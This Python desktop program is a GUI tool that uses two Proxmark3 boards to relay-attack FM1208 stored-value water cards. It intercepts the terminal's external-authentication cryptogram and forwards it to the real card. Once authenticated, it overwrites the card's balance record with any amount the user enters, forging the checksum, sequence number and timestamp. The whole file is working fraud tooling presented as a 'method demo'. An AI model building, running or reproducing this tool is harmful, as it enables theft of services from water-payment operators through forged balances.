# -*- coding: utf-8 -*-
"""
水卡 MITM 助手  (FM1208 / FMCOS 保活读写 · 方法演示 GUI)
Windows 桌面 GUI (tkinter)

硬件：两台 Proxmark3 Easy（均刷 iceman master，含 FLAG_SIM_APDU）
  - Proxmark3 (01)｜读取板：USB 接电脑，真卡平放在其天线正中（勿动）
  - Proxmark3 (02)｜模拟板：放在水控机（终端）感应区上（板上不放卡）

底层流程（MITM 保活）：
  读取板 (01):  SELECT 3F00 -> SELECT 3F01(waterapp) -> GET CHALLENGE，-k 保持射频场
  模拟板 (02):  waterapp_sim -u <UID> -r <RND>   （冒充这张卡应答终端）
  终端        :  GET CHALLENGE（拿到同一 RND）-> EXTERNAL AUTH (<CE>)
  程序        :  截获 <CE> -> 立即经读取板回填真卡 (0082000008<CE>) -> 真卡回 9000
                 读记录 / (可选) 构造记录并写 1+2 / 回读验证
"""
import os, sys, re, time, json, queue, threading, subprocess, datetime
import tkinter as tk
from tkinter import ttk

if getattr(sys, 'frozen', False):
    # PyInstaller 打包后：__file__ 在临时解包目录，日志与数据应落在 exe 同级目录
    BASE = os.path.dirname(os.path.abspath(sys.executable))
else:
    BASE = os.path.dirname(os.path.abspath(__file__))
LOGDIR = os.path.join(BASE, 'logs')
os.makedirs(LOGDIR, exist_ok=True)

# ==== 本机路径配置（按你的环境修改，或设置同名环境变量）====
# 两块 Proxmark3 Easy 使用同一份 iceman master 客户端（ProxSpace2 自编译）
CLIENT_EXE = os.environ.get('PM3_CLIENT_EXE', r'<PROXSPACE>\pm3\proxmark3\client\proxmark3.exe')
CLIENT_CWD = os.environ.get('PM3_CLIENT_CWD', r'<PROXSPACE>\pm3\proxmark3\client')
CLIENT_PATH_PRE = os.environ.get('PM3_CLIENT_PATH_PRE', r'<PROXSPACE>\msys2\ucrt64\bin;<PROXSPACE>\msys2\usr\bin')

# Proxmark3 (01) 读取板的 USB 序列号特征：用于自动区分两块同型号板子；
# 留空或保持占位符则按枚举顺序兜底（也可在界面下拉框手动选择 COM）
READER_SERIAL_HINT = os.environ.get('PM3_READER_SERIAL_HINT', '<READER_BOARD_SERIAL>')
CREATE_NO_WINDOW = 0x08000000 if os.name == 'nt' else 0


# --------------------------------------------------------------------------
# 设备发现
# --------------------------------------------------------------------------
def list_boards():
    """通过 WMI 找 VID_9AC4 的串口设备，返回 [(COMx, pnp_id), ...]"""
    ps = ("[Console]::OutputEncoding=[Text.Encoding]::UTF8; "
          "Get-CimInstance Win32_PnPEntity | Where-Object { $_.PNPDeviceID -match 'VID_9AC4' } | "
          "ForEach-Object { $_.PNPDeviceID + '|' + $_.Name }")
    try:
        r = subprocess.run(['powershell', '-NoProfile', '-Command', ps],
                           capture_output=True, text=True, timeout=20,
                           encoding='utf-8', errors='replace',
                           creationflags=CREATE_NO_WINDOW)
        boards = []
        for line in r.stdout.splitlines():
            if '|' not in line:
                continue
            pnp, name = line.split('|', 1)
            m = re.search(r'\(COM(\d+)\)', name)
            if m:
                boards.append(('COM' + m.group(1), pnp.strip()))
        return boards
    except Exception:
        return []


def pick_ports(boards):
    """按序列号特征区分读取板 (01) / 模拟板 (02)；认不出时按枚举顺序兜底"""
    reader = emu = None
    others = []
    hint = READER_SERIAL_HINT.strip()
    valid_hint = bool(hint) and '<' not in hint
    for com, pnp in boards:
        if valid_hint and hint.upper() in pnp.upper():
            reader = com
        else:
            others.append(com)
    if reader is None and others:
        reader = others.pop(0)
    if emu is None and others:
        emu = others.pop(0)
    return reader, emu


# --------------------------------------------------------------------------
# 记录解析 / 构造
# --------------------------------------------------------------------------
def parse_record(h):
    """解析 17 字节记录 -> dict"""
    h = h.strip().upper()
    b = bytes.fromhex(h)
    if len(b) != 17:
        raise ValueError('record length != 17')
    bal = int.from_bytes(b[0:4], 'little')
    cum = int.from_bytes(b[4:8], 'little')
    d, t = h[16:22], h[22:28]
    seq = int.from_bytes(b[14:16], 'little')
    cs = b[16]
    calc = sum(b[0:16]) & 0xFF
    return {
        'hex': h,
        'balance': bal,
        'cum': cum,
        'total': bal + cum,
        'date': '%s-%s-%s' % (d[0:2], d[2:4], d[4:6]),
        'time': '%s:%s:%s' % (t[0:2], t[2:4], t[4:6]),
        'seq': seq,
        'checksum': cs,
        'checksum_ok': (cs == calc),
    }


def _bcd(n):
    return ((n // 10) << 4) | (n % 10)


def build_record(rec_hex, target_raw, now=None):
    """构造新 17 字节记录：余额=target_raw，累计=max(0, total-target)，时间=now，序号+1，校验和重算"""
    b = bytes.fromhex(rec_hex)
    total = int.from_bytes(b[0:4], 'little') + int.from_bytes(b[4:8], 'little')
    bal = int(target_raw)
    cum = max(0, total - bal)
    seq = (int.from_bytes(b[14:16], 'little') + 1) & 0xFFFF
    now = now or datetime.datetime.now()
    r = bytearray(17)
    r[0:4] = bal.to_bytes(4, 'little')
    r[4:8] = cum.to_bytes(4, 'little')
    r[8] = _bcd(now.year % 100)
    r[9] = _bcd(now.month)
    r[10] = _bcd(now.day)
    r[11] = _bcd(now.hour)
    r[12] = _bcd(now.minute)
    r[13] = _bcd(now.second)
    r[14:16] = seq.to_bytes(2, 'little')
    r[16] = sum(r[0:16]) & 0xFF
    return r.hex().upper(), {'balance': bal, 'cum': cum, 'seq': seq, 'total': total}


# --------------------------------------------------------------------------
# 子进程客户端
# --------------------------------------------------------------------------
class ProcClient:
    def __init__(self, exe, cwd, env, args, logpath):
        self.lines = []
        self.lock = threading.Lock()
        self._logf = open(logpath, 'w', encoding='utf-8', errors='replace')
        self.p = subprocess.Popen(args, cwd=cwd, env=env,
                                  stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                  stderr=subprocess.STDOUT, text=True,
                                  encoding='utf-8', errors='replace', bufsize=1,
                                  creationflags=CREATE_NO_WINDOW)
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        try:
            for line in iter(self.p.stdout.readline, ''):
                line = line.rstrip('\r\n')
                with self.lock:
                    self.lines.append(line)
                try:
                    self._logf.write(line + '\n')
                    self._logf.flush()
                except Exception:
                    pass
        except Exception as e:
            with self.lock:
                self.lines.append('[reader-error] %r' % (e,))

    def send(self, s):
        try:
            self.p.stdin.write(s + '\n')
            self.p.stdin.flush()
        except Exception:
            pass

    def pos(self):
        with self.lock:
            return len(self.lines)

    def wait_re(self, pattern, timeout, start=0):
        rx = re.compile(pattern)
        deadline = time.time() + timeout
        while time.time() < deadline:
            with self.lock:
                for i in range(start, len(self.lines)):
                    m = rx.search(self.lines[i])
                    if m:
                        return i, m
            time.sleep(0.04)
        return None

    def lines_since(self, start):
        with self.lock:
            return list(self.lines[start:])

    def close(self):
        try:
            self.p.terminate()
        except Exception:
            pass
        try:
            self._logf.close()
        except Exception:
            pass


def wait_resp_lines(c, start, timeout=2.0):
    deadline = time.time() + timeout
    while time.time() < deadline:
        ls = [l for l in c.lines_since(start) if '<<<' in l]
        if ls:
            return ls
        time.sleep(0.04)
    return [l for l in c.lines_since(start) if '<<<' in l]


def client_env():
    e = dict(os.environ)
    e['PATH'] = CLIENT_PATH_PRE + ';' + e.get('PATH', '')
    return e

def get_uid(reader_port, log):
    """用独立子进程跑一次 hf 14a info 读 UID"""
    for attempt in range(3):
        try:
            r = subprocess.run([CLIENT_EXE, reader_port, '-f', '--incognito', '-c', 'hf 14a info'],
                               cwd=CLIENT_CWD, env=client_env(), capture_output=True, text=True,
                               encoding='utf-8', errors='replace', timeout=20,
                               creationflags=CREATE_NO_WINDOW)
            m = re.search(r'UID:\s*([0-9A-Fa-f]{2}(?:\s+[0-9A-Fa-f]{2}){3,})', r.stdout.replace('\r', ''))
            if m:
                return m.group(1).replace(' ', '').upper()
        except Exception as e:
            log('  hf 14a info 尝试 %d 出错: %r' % (attempt + 1, e))
        time.sleep(0.3)
    return None


# --------------------------------------------------------------------------
# MITM 保活流程
# --------------------------------------------------------------------------
class FlowError(Exception):
    pass


def run_flow(reader_port, emu_port, mode, target_raw, log):
    """
    mode: 'read' or 'write'
    返回 dict: uid, rnd, ce, rec_before(dict), rec_after(dict), wrote(bool), write_ok(bool), ...
    """
    ts = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
    log('开始：Proxmark3 (01) 读取板 %s / Proxmark3 (02) 模拟板 %s' % (reader_port, emu_port))

    log('读取卡 UID ...')
    uid = get_uid(reader_port, log)
    if not uid:
        raise FlowError('读不到卡。请确认真卡平放在读取板 (01) 天线正中（板子不要动），再试。')
    log('卡 UID: %s  (FM1208/FMCOS)' % uid)

    reader = None
    emu = None
    try:
        reader = ProcClient(CLIENT_EXE, CLIENT_CWD, client_env(), [CLIENT_EXE, reader_port, '-f', '--incognito'],
                         os.path.join(LOGDIR, 'flow_%s_reader.log' % ts))
        if not reader.wait_re(r'Communicating|pm3 -->', 8):
            raise FlowError('读取板 (01) 客户端连不上（%s）。请检查 Proxmark3 (01) 的 USB 是否插好。' % reader_port)
        log('读取板 (01) 已连接，开始选应用并取挑战 ...')

        # 1) SELECT 3F00 -> 3F01 -> GET CHALLENGE，-k 保持场
        rnd = None
        for attempt in range(1, 4):
            p0 = reader.pos()
            reader.send('hf 14a apdu -s -k -d 00A40000023F00')
            time.sleep(0.45)
            reader.send('hf 14a apdu -k -d 00A40000023F01')
            r = reader.wait_re(r'6F1084087761746572617070', 2.0, p0)
            if not r:
                log('  第 %d 次选 waterapp 未应答，重试 ...' % attempt)
                continue
            reader.send('hf 14a apdu -k -d 0084000008')
            r2 = reader.wait_re(r'<<<\s*([0-9A-Fa-f]{16})9000', 2.5, r[0])
            if r2:
                rnd = r2[1].group(1).upper()
                break
            log('  第 %d 次 GET CHALLENGE 未应答，重试 ...' % attempt)
        if not rnd:
            raise FlowError('真卡没有应答（SELECT/GET CHALLENGE 失败）。请把卡摆正贴紧读取板 (01) 天线。')
        log('RND = %s （真卡挑战，已保持射频场）' % rnd)

        # 2) 模拟板 (02) 启动模拟卡脚本
        log('启动模拟板 (02) 模拟卡脚本（waterapp_sim）...')
        emu = ProcClient(CLIENT_EXE, CLIENT_CWD, client_env(),
                         [CLIENT_EXE, emu_port, '-f', '--incognito', '-c',
                          'script run waterapp_sim -u %s -r %s' % (uid, rnd)],
                         os.path.join(LOGDIR, 'flow_%s_emu.log' % ts))
        if not emu.wait_re(r'WATERAPP_SIM ready', 15):
            raise FlowError('模拟板 (02) 模拟卡未就绪。\n可能原因：模拟板停在上一次的模拟状态。\n'
                            '解决方法：按一下 Proxmark3 (02) 模拟板上的物理按钮，等 1 秒后再试。')
        log('模拟卡就绪（UID %s，RND %s），等待水控机认证 ...' % (uid, rnd))

        # 3) 等水控机发出 EXTERNAL AUTH
        r = emu.wait_re(r'EXTERNAL_AUTH\s+([0-9A-Fa-f]+)', 60)
        if not r:
            raise FlowError('60 秒内没等到水控机的 EXTERNAL AUTH。\n'
                            '请确认模拟板 (02) 已贴在水控机感应区（不要放真卡），然后重试。')
        apdu = r[1].group(1).upper()
        ce = apdu[10:] if (len(apdu) == 26 and apdu.startswith('0082000008')) else apdu[-16:]
        log('拦截到 EXTERNAL AUTH，CE = %s → 立即回填真卡 ...' % ce)

        # 4) 把 CE 发给真卡
        p1 = reader.pos()
        reader.send('hf 14a apdu -k -d 0082000008%s' % ce)
        wait_resp_lines(reader, p1, 3.0)
        time.sleep(0.25)
        tail = reader.lines_since(p1)
        auth_ok = any(('9000' in l and '<<<' in l) for l in tail)
        if not auth_ok:
            raise FlowError('真卡拒绝了 CE（没有返回 9000）。可能密钥不同或卡被移动。')
        log('真卡 EXTERNAL AUTH → 9000  （认证通过，安全状态已提升）')

        # 5) 读当前记录
        p2 = reader.pos()
        reader.send('hf 14a apdu -k -d 00A40000020015')
        wait_resp_lines(reader, p2, 1.5)
        time.sleep(0.15)
        rec_before = None
        for attempt in range(1, 4):
            p3 = reader.pos()
            reader.send('hf 14a apdu -k -d 00B201BC00')
            rr = reader.wait_re(r'<<<\s*([0-9A-Fa-f]{34})9000', 2.5, p3)
            if rr:
                rec_before = rr[1].group(1).upper()
                break
            log('  读记录无应答，重试 %d ...' % attempt)
            time.sleep(0.35)
        if not rec_before:
            raise FlowError('读取记录失败（射频丢帧）。请重试一次。')
        before = parse_record(rec_before)
        log('当前记录: 余额 %d ｜ 累计 %d ｜ 合计 %d ｜ %s %s ｜ 序号 %d ｜ 校验 %s'
            % (before['balance'], before['cum'], before['total'],
               before['date'], before['time'], before['seq'],
               '%02X ✓' % before['checksum'] if before['checksum_ok'] else '%02X ✗' % before['checksum']))

        res = {'uid': uid, 'rnd': rnd, 'ce': ce, 'auth_ok': True,
               'before': before, 'mode': mode, 'wrote': False, 'write_ok': False,
               'target_raw': None, 'after': None}

        if mode == 'write':
            rec_new, info = build_record(rec_before, target_raw)
            newinfo = parse_record(rec_new)
            log('准备写入: 余额 %d ｜ 累计 %d ｜ %s %s ｜ 序号 %d ｜ 校验 %02X'
                % (newinfo['balance'], newinfo['cum'], newinfo['date'], newinfo['time'],
                   newinfo['seq'], newinfo['checksum']))
            ok1 = False
            for attempt in range(1, 3):
                p4 = reader.pos()
                reader.send('hf 14a apdu -k -d 00DC01BC11%s' % rec_new)
                wait_resp_lines(reader, p4, 2.5)
                time.sleep(0.25)
                t1 = reader.lines_since(p4)
                ok1 = any(('9000' in l and '<<<' in l) for l in t1)
                if ok1:
                    break
                log('  UPDATE RECORD 1 无应答，重试 %d ...' % attempt)
                time.sleep(0.3)
            if not ok1:
                raise FlowError('UPDATE RECORD 1 写入失败（未返回 9000）。')
            log('UPDATE RECORD 1 → 9000')

            ok2 = False
            for attempt in range(1, 3):
                p5 = reader.pos()
                reader.send('hf 14a apdu -k -d 00DC02BC11%s' % rec_new)
                wait_resp_lines(reader, p5, 2.5)
                time.sleep(0.25)
                t2 = reader.lines_since(p5)
                ok2 = any(('9000' in l and '<<<' in l) for l in t2)
                if ok2:
                    break
                log('  UPDATE RECORD 2 无应答，重试 %d ...' % attempt)
                time.sleep(0.3)
            if not ok2:
                raise FlowError('UPDATE RECORD 2 写入失败（记录1已写入但记录2未成功，请重新读取确认）。')
            log('UPDATE RECORD 2 → 9000')

            rec_after = None
            for attempt in range(1, 4):
                p6 = reader.pos()
                reader.send('hf 14a apdu -k -d 00B201BC00')
                rb = reader.wait_re(r'<<<\s*([0-9A-Fa-f]{34})9000', 2.5, p6)
                if rb:
                    rec_after = rb[1].group(1).upper()
                    break
                time.sleep(0.3)
            if rec_after is None:
                raise FlowError('写入后回读失败。请重新读取余额确认。')
            after = parse_record(rec_after)
            write_ok = (rec_after == rec_new)
            log('回读记录: %s  → %s' % (rec_after, '与写入一致 ✓' if write_ok else '与写入不一致 ✗'))
            res.update({'wrote': True, 'write_ok': write_ok, 'target_raw': target_raw, 'after': after})

        log('流程完成。')
        return res

    finally:
        # 收尾：尝试优雅结束模拟卡脚本（发回车），等待片刻；再兜底终止
        if emu is not None:
            try:
                emu.send('')
            except Exception:
                pass
            try:
                emu.p.wait(timeout=1.2)
            except Exception:
                pass
        if reader is not None:
            try:
                reader.send('exit')
            except Exception:
                pass
            time.sleep(0.2)
        if reader is not None:
            reader.close()
        if emu is not None:
            emu.close()


# --------------------------------------------------------------------------
# GUI
# --------------------------------------------------------------------------
class App:
    def __init__(self, root):
        import tkinter.font as tkfont
        self.root = root
        self.q = queue.Queue()
        self.busy = False
        self.boards = []
        self.reader_var = tk.StringVar()
        self.emu_var = tk.StringVar()
        self.status_var = tk.StringVar(value='就绪')
        self.result = None

        root.title('水卡 MITM 助手  ·  FM1208 / FMCOS 保活读写')
        root.geometry('980x780')
        root.minsize(900, 700)
        root.configure(bg='#eef1f7')

        # ---------- styles ----------
        st = ttk.Style()
        try:
            st.theme_use('clam')
        except Exception:
            pass
        bg = '#eef1f7'; card = '#ffffff'; accent = '#2563eb'; okc = '#16a34a'; txt = '#111827'; sub = '#6b7280'
        st.configure('TFrame', background=bg)
        st.configure('Card.TFrame', background=card)
        st.configure('Card.TLabel', background=card, foreground=txt)
        st.configure('Sub.TLabel', background=card, foreground=sub, font=('Microsoft YaHei UI', 9))
        st.configure('H1.TLabel', background=bg, foreground='#1e293b', font=('Microsoft YaHei UI', 15, 'bold'))
        st.configure('Big.TLabel', background=card, foreground=accent, font=('Microsoft YaHei UI', 30, 'bold'))
        st.configure('Val.TLabel', background=card, foreground=txt, font=('Microsoft YaHei UI', 11))
        st.configure('Accent.TButton', font=('Microsoft YaHei UI', 10, 'bold'), foreground='#ffffff', background=accent)
        st.map('Accent.TButton', background=[('active', '#1d4ed8'), ('disabled', '#93c5fd')])
        st.configure('Green.TButton', font=('Microsoft YaHei UI', 10, 'bold'), foreground='#ffffff', background=okc)
        st.map('Green.TButton', background=[('active', '#15803d'), ('disabled', '#86efac')])
        st.configure('TButton', font=('Microsoft YaHei UI', 9), padding=6)
        st.configure('TEntry', font=('Microsoft YaHei UI', 11))
        st.configure('TCombobox', font=('Microsoft YaHei UI', 10))

        wrap = ttk.Frame(root, padding=14)
        wrap.pack(fill='both', expand=True)

        # header
        head = ttk.Frame(wrap)
        head.pack(fill='x')
        ttk.Label(head, text='水卡 MITM 助手', style='H1.TLabel').pack(side='left')
        ttk.Label(head, text='   FM1208 · 保活会话 · 读 / 改余额', style='H1.TLabel',
                  foreground='#64748b').pack(side='left', padx=(8, 0))
        self.status_lbl = tk.Label(head, textvariable=self.status_var, bg=bg, fg='#64748b',
                                   font=('Microsoft YaHei UI', 9))
        self.status_lbl.pack(side='right')

        # ---- device row ----
        dev = tk.Frame(wrap, bg=card, highlightbackground='#dbe2ef', highlightthickness=1)
        dev.pack(fill='x', pady=(10, 8))
        inner = tk.Frame(dev, bg=card)
        inner.pack(fill='x', padx=12, pady=10)
        tk.Label(inner, text='Proxmark3 (01)｜读取板', bg=card, fg=txt, font=('Microsoft YaHei UI', 9, 'bold')).grid(row=0, column=0, sticky='w')
        self.cb_reader = ttk.Combobox(inner, textvariable=self.reader_var, width=8, state='readonly', values=[])
        self.cb_reader.grid(row=0, column=1, padx=(6, 18))
        tk.Label(inner, text='Proxmark3 (02)｜模拟板', bg=card, fg=txt, font=('Microsoft YaHei UI', 9, 'bold')).grid(row=0, column=2, sticky='w')
        self.cb_emu = ttk.Combobox(inner, textvariable=self.emu_var, width=8, state='readonly', values=[])
        self.cb_emu.grid(row=0, column=3, padx=(6, 18))
        ttk.Button(inner, text='刷新设备', command=self.refresh_boards).grid(row=0, column=4)
        tk.Label(inner, text='两块 Proxmark3 Easy 同时接到电脑；读取板 (01) 放真卡，模拟板 (02) 贴水控机。若模拟板提示未就绪，按一下它的物理按钮。',
                 bg=card, fg=sub, font=('Microsoft YaHei UI', 8)).grid(row=1, column=0, columnspan=5, sticky='w', pady=(6, 0))

        # ---- instructions ----
        ins = tk.Frame(wrap, bg='#e0ecff', highlightbackground='#bcd4ff', highlightthickness=1)
        ins.pack(fill='x', pady=(0, 8))
        tk.Label(ins, text='放置方法', bg='#e0ecff', fg='#1e3a8a', font=('Microsoft YaHei UI', 9, 'bold')).pack(anchor='w', padx=12, pady=(6, 0))
        tk.Label(ins,
                 text='①  把真卡平放在「Proxmark3 (01) 读取板」天线正中，贴紧不动        ②  「Proxmark3 (02) 模拟板」放在水控机感应区上（不用放真卡）\n'
                      '③  点下面「读取余额」（会触发水控机一次正常刷卡流程）    ④  输入目标金额后点「修改余额」，程序自动写卡并回读验证',
                 bg='#e0ecff', fg='#1e3a8a', font=('Microsoft YaHei UI', 9), justify='left').pack(anchor='w', padx=12, pady=(2, 8))

        # ---- data card ----
        data = tk.Frame(wrap, bg=card, highlightbackground='#dbe2ef', highlightthickness=1)
        data.pack(fill='x', pady=(0, 8))
        di = tk.Frame(data, bg=card)
        di.pack(fill='x', padx=16, pady=12)

        # left: big balance
        left = tk.Frame(di, bg=card)
        left.pack(side='left', anchor='n')
        tk.Label(left, text='卡内余额', bg=card, fg=sub, font=('Microsoft YaHei UI', 10)).pack(anchor='w')
        self.balance_var = tk.StringVar(value='--.--')
        ttk.Label(left, textvariable=self.balance_var, style='Big.TLabel').pack(anchor='w')
        self.balance_raw_var = tk.StringVar(value='等待读取 ...')
        tk.Label(left, textvariable=self.balance_raw_var, bg=card, fg=sub, font=('Microsoft YaHei UI', 9)).pack(anchor='w')

        # right: details grid
        right = tk.Frame(di, bg=card)
        right.pack(side='left', fill='x', expand=True, padx=(30, 0))
        self.fields = {}
        rows = [('uid', '卡 UID'), ('cum', '累计'), ('total', '合计 (余额+累计)'),
                ('time', '记录时间'), ('seq', '序号'), ('chk', '校验和')]
        for i, (k, lab) in enumerate(rows):
            tk.Label(right, text=lab, bg=card, fg=sub, font=('Microsoft YaHei UI', 9)).grid(row=i, column=0, sticky='w', pady=2)
            v = tk.StringVar(value='—')
            self.fields[k] = v
            tk.Label(right, textvariable=v, bg=card, fg=txt, font=('Microsoft YaHei UI', 10, 'bold')).grid(row=i, column=1, sticky='w', padx=(14, 0), pady=2)

        # record hex line
        hx = tk.Frame(data, bg='#f8fafc')
        hx.pack(fill='x', padx=12, pady=(0, 10))
        tk.Label(hx, text='17字节记录', bg='#f8fafc', fg=sub, font=('Microsoft YaHei UI', 8)).pack(side='left', padx=(6, 8))
        self.hex_var = tk.StringVar(value='—')
        tk.Label(hx, textvariable=self.hex_var, bg='#f8fafc', fg='#334155', font=('Consolas', 10)).pack(side='left')

        # ---- actions ----
        act = tk.Frame(wrap, bg=card, highlightbackground='#dbe2ef', highlightthickness=1)
        act.pack(fill='x', pady=(0, 8))
        ai = tk.Frame(act, bg=card)
        ai.pack(fill='x', padx=14, pady=12)

        self.btn_read = ttk.Button(ai, text='①  读取余额', style='Accent.TButton', command=lambda: self.start('read'))
        self.btn_read.grid(row=0, column=0, sticky='w')

        tk.Frame(ai, bg=card, width=20).grid(row=0, column=1)

        tk.Label(ai, text='②  目标余额 (元)：', bg=card, fg=txt, font=('Microsoft YaHei UI', 10)).grid(row=0, column=2, sticky='e')
        self.amount_var = tk.StringVar(value='100.00')
        self.entry_amount = ttk.Entry(ai, textvariable=self.amount_var, width=12, justify='right')
        self.entry_amount.grid(row=0, column=3, padx=(4, 10))
        self.btn_write = ttk.Button(ai, text='修改余额并回读验证', style='Green.TButton', command=lambda: self.start('write'))
        self.btn_write.grid(row=0, column=4, sticky='w')

        tk.Label(act, text='提示：写入时累计 = 合计 − 目标余额（目标超过合计时累计置 0）；时间更新为当前时间、序号 +1、校验和自动重算。',
                 bg=card, fg=sub, font=('Microsoft YaHei UI', 8)).pack(anchor='w', padx=14, pady=(0, 8))

        # ---- log ----
        logf = tk.Frame(wrap, bg=card, highlightbackground='#dbe2ef', highlightthickness=1)
        logf.pack(fill='both', expand=True)
        tk.Label(logf, text='运行日志', bg=card, fg=sub, font=('Microsoft YaHei UI', 9, 'bold')).pack(anchor='w', padx=12, pady=(8, 2))
        lf = tk.Frame(logf, bg=card)
        lf.pack(fill='both', expand=True, padx=10, pady=(0, 10))
        self.text = tk.Text(lf, height=12, bg='#0f172a', fg='#e2e8f0', insertbackground='#e2e8f0',
                            font=('Consolas', 9), relief='flat', wrap='word')
        sb = ttk.Scrollbar(lf, command=self.text.yview)
        self.text.configure(yscrollcommand=sb.set)
        self.text.pack(side='left', fill='both', expand=True)
        sb.pack(side='right', fill='y')
        self.text.insert('end', '准备就绪。请按上方说明摆好两块板子与卡片，然后点「读取余额」。\n')
        self.text.configure(state='disabled')

        self.refresh_boards()
        self.root.after(100, self.poll_queue)

    # ---------- ui helpers ----------
    def log(self, s):
        self.q.put(('log', s))

    def append_log(self, s):
        self.text.configure(state='normal')
        self.text.insert('end', s + '\n')
        self.text.see('end')
        self.text.configure(state='disabled')

    def set_busy(self, busy):
        self.busy = busy
        state = 'disabled' if busy else 'normal'
        try:
            self.btn_read.configure(state=state)
            self.btn_write.configure(state=state)
            self.entry_amount.configure(state=state)
        except Exception:
            pass

    def refresh_boards(self):
        self.boards = list_boards()
        coms = [c for c, _ in self.boards]
        reader, emu = pick_ports(self.boards)
        self.cb_reader['values'] = coms
        self.cb_emu['values'] = coms
        if reader:
            self.reader_var.set(reader)
        if emu:
            self.emu_var.set(emu)
        if len(coms) >= 2:
            self.status_var.set('已检测到 2 块板子')
            self.status_lbl.configure(fg='#16a34a')
        elif len(coms) == 1:
            self.status_var.set('只检测到 1 块板子')
            self.status_lbl.configure(fg='#d97706')
        else:
            self.status_var.set('未检测到 Proxmark3（请检查 USB）')
            self.status_lbl.configure(fg='#dc2626')

    def poll_queue(self):
        try:
            while True:
                kind, data = self.q.get_nowait()
                if kind == 'log':
                    self.append_log(data)
                elif kind == 'result':
                    self.show_result(data)
                elif kind == 'error':
                    self.append_log('!! ' + data)
                    self.status_var.set('出错')
                    self.status_lbl.configure(fg='#dc2626')
                elif kind == 'busy':
                    self.set_busy(data)
        except queue.Empty:
            pass
        self.root.after(100, self.poll_queue)

    def show_result(self, res):
        b = res['before']
        self.balance_var.set('%.2f' % (b['balance'] / 100.0))
        self.balance_raw_var.set('原始值 %d  (0x%08X)' % (b['balance'], b['balance']))
        self.fields['uid'].set(res['uid'])
        self.fields['cum'].set('%d' % b['cum'])
        self.fields['total'].set('%d' % b['total'])
        self.fields['time'].set('%s %s' % (b['date'], b['time']))
        self.fields['seq'].set('%d' % b['seq'])
        self.fields['chk'].set('%02X %s' % (b['checksum'], 'OK' if b['checksum_ok'] else 'BAD'))
        if res.get('wrote') and res.get('after'):
            a = res['after']
            if res['write_ok']:
                self.balance_var.set('%.2f' % (a['balance'] / 100.0))
                self.balance_raw_var.set('原始值 %d  (已写入并回读)  UID %s' % (a['balance'], res['uid']))
                self.fields['cum'].set('%d' % a['cum'])
                self.fields['total'].set('%d' % a['total'])
                self.fields['time'].set('%s %s' % (a['date'], a['time']))
                self.fields['seq'].set('%d' % a['seq'])
                self.fields['chk'].set('%02X %s' % (a['checksum'], 'OK' if a['checksum_ok'] else 'BAD'))
                self.hex_var.set(a['hex'])
                self.status_var.set('写入成功 · 已回读验证')
                self.status_lbl.configure(fg='#16a34a')
            else:
                self.hex_var.set(a['hex'])
                self.status_var.set('回读不一致，请重新读取确认')
                self.status_lbl.configure(fg='#dc2626')
        else:
            self.hex_var.set(b['hex'])
            self.status_var.set('读取成功')
            self.status_lbl.configure(fg='#16a34a')
        with open(os.path.join(LOGDIR, 'last_result.json'), 'w', encoding='utf-8') as f:
            json.dump(res, f, ensure_ascii=False, indent=2)

    def start(self, mode):
        if self.busy:
            return
        reader_port = self.reader_var.get().strip()
        emu_port = self.emu_var.get().strip()
        if not reader_port or not emu_port:
            self.append_log('!! 请先刷新并选择读取板 (01)/模拟板 (02) 的串口')
            return
        target_raw = None
        if mode == 'write':
            s = self.amount_var.get().strip()
            try:
                val = float(s)
                if val < 0 or val > 42949672.95:
                    raise ValueError
                target_raw = int(round(val * 100))
            except Exception:
                self.append_log('!! 金额格式不对（例：100.00），请输入非负数字')
                return

        self.set_busy(True)
        self.status_var.set('运行中 ...')
        self.status_lbl.configure(fg='#2563eb')

        def work():
            try:
                res = run_flow(reader_port, emu_port, mode, target_raw, self.log)
                self.q.put(('result', res))
            except FlowError as e:
                self.q.put(('error', str(e)))
            except Exception as e:
                self.q.put(('error', '未预期错误: %r' % (e,)))
            finally:
                self.q.put(('busy', False))

        threading.Thread(target=work, daemon=True).start()


def main():
    if '--selftest' in sys.argv:
        # 简单自测：记录解析/构造（使用虚构示例数据，不对应任何真实卡片）
        rec = '3930000088130000260102030405070040'
        d = parse_record(rec)
        assert d['balance'] == 12345 and d['cum'] == 5000 and d['checksum_ok']
        new, info = build_record(rec, 20000, datetime.datetime(2026, 1, 2, 3, 4, 6))
        assert len(new) == 34 and new == '204E0000000000002601020304060800AC'
        nd = parse_record(new)
        assert nd['checksum_ok'] and nd['balance'] == 20000 and nd['seq'] == 8
        try:
            with open(os.path.join(LOGDIR, 'selftest.txt'), 'w', encoding='utf-8') as f:
                f.write('SELFTEST OK ' + new + '\n')
        except Exception:
            pass
        print('SELFTEST OK', new)
        return 0

    import tkinter as tk
    root = tk.Tk()
    try:
        root.tk.call('tk', 'scaling', 1.2)
    except Exception:
        pass
    App(root)

    if '--uicheck' in sys.argv:
        # 无人值守界面自检：构建完主窗口后立即检查标题/尺寸/可见性并退出
        def _uicheck():
            info = {}
            try:
                root.update_idletasks()
                info['title'] = root.title()
                info['geom'] = '%dx%d+%d+%d' % (root.winfo_width(), root.winfo_height(),
                                                root.winfo_rootx(), root.winfo_rooty())
                info['mapped'] = int(root.winfo_ismapped())
                info['tk'] = root.tk.call('info', 'patchlevel')
            except Exception as e:
                info['err'] = repr(e)
            try:
                with open(os.path.join(LOGDIR, 'uicheck.txt'), 'w', encoding='utf-8') as f:
                    f.write('UICHECK OK ' + json.dumps(info, ensure_ascii=False) + '\n')
            except Exception:
                pass
            root.destroy()
        root.after(2500, _uicheck)

    root.mainloop()
    return 0


if __name__ == '__main__':
    sys.exit(main())
